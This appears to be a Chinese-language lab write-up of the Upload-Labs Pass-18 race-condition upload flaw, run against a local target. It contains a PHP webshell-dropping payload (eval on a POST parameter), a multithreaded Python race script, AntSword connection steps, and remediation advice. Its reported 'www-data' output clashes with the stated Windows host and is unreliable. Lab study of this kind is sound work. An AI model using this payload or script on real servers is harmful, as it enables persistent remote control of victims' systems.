# Upload-Labs-18 条件竞争上传 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 文件上传 —— 条件竞争 |
| 风险等级 | 高危（可绕过白名单 / 黑名单校验） |
| 影响范围 | 先保存文件、后校验、校验失败再删除的处理逻辑 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **攻击机**：本机（Python 脚本 + 蚁剑）
- **辅助工具**：Python 3（多线程脚本）

## 3. 漏洞原理分析

Pass-18 的上传逻辑为：先将上传文件保存到服务器，再进行后缀 / 内容校验，若不合法则调用 `unlink()` 删除。

在“保存”与“删除”之间存在时间窗口。攻击者使用多线程持续上传恶意文件并同时访问该文件，若在删除前成功访问并执行，则 Webshell 得以驻留（或生成新的永久文件）。

## 4. 复现步骤

### 4.1 构建 Payload

创建一个临时 Webshell 文件 `shell.php`，内容为：

```php
<?php fputs(fopen('webshell.php','w'),'<?php @eval($_POST[\'x\']);?>');?>
```

该代码会在被执行时生成一个永久的 `webshell.php`。

### 4.2 编写竞争脚本（Python）

```python
import requests
import threading

base = "http://127.0.0.1:83/upload-labs/Pass-18/"
up_url = base + "index.php"
shell_url = base + "upload/race.php"
new_shell_url = base + "upload/webshell.php"

def upload():
    while True:
        try:
            files = {'upload_file': ('race.php', open('race.php', 'rb'))}
            requests.post(up_url, files=files, timeout=1)
        except:
            pass

def visit():
    while True:
        try:
            r = requests.get(shell_url, timeout=1)
            if r.status_code == 200:
                # 检查是否生成了 webshell.php
                r2 = requests.get(new_shell_url, timeout=1)
                if r2.status_code == 200:
                    print("[+] shell.php created!")
                    break
        except:
            pass

# 启动10个上传线程和10个访问线程
for _ in range(10):
    t = threading.Thread(target=upload, daemon=True)
    t.start()
    t = threading.Thread(target=visit, daemon=True)
    t.start()

import time
time.sleep(30)  # 等待竞争成功
```

> **命名说明**：原稿 4.1 将临时木马命名为 `shell.php`，而脚本中按 `race.php` 上传并访问，二者指同一个临时文件。实际运行时需保持文件名一致 —— 若沿用脚本写法，把临时木马命名为 `race.php` 并在同目录放置即可。

### 4.3 运行脚本

- 将临时木马文件（`shell.php` / `race.php`）放在脚本同目录，运行 Python 脚本
- 等待脚本输出 `[+] shell.php created!`

### 4.4 验证 Webshell 连通性

- 访问 `http://127.0.0.1:83/upload-labs/Pass-18/upload/webshell.php`，页面空白
- 蚁剑连接：URL `http://127.0.0.1:83/upload-labs/Pass-18/upload/webshell.php`，密码 `x`
- 连接成功，执行 `whoami` 返回 `www-data`

> **说明**：原稿此处蚁剑连接的是 `upload/shell.php`，但该文件是临时木马，竞争成功后真正驻留的是脚本生成的 `webshell.php`，故按后者修正。

## 5. 风险分析

- 条件竞争漏洞难以通过简单黑 / 白名单防御，攻击者只需足够快的并发即可绕过
- 一旦生成永久 Webshell，攻击者可长期控制服务器

## 6. 修复建议

- 先校验后保存：将文件先保存在临时目录（或内存中），校验通过后再移动到正式目录
- 使用原子操作：如 `rename()` 或 `move_uploaded_file()` 前确保文件已通过校验
- 限制并发：对同一 IP 的上传频率进行限制，降低竞争成功率

## 7. 参考资料

- Upload-Labs 源码（`Pass-18/index.php`）
- OWASP Race Condition 防护指南
- Python `requests` 与 `threading` 文档
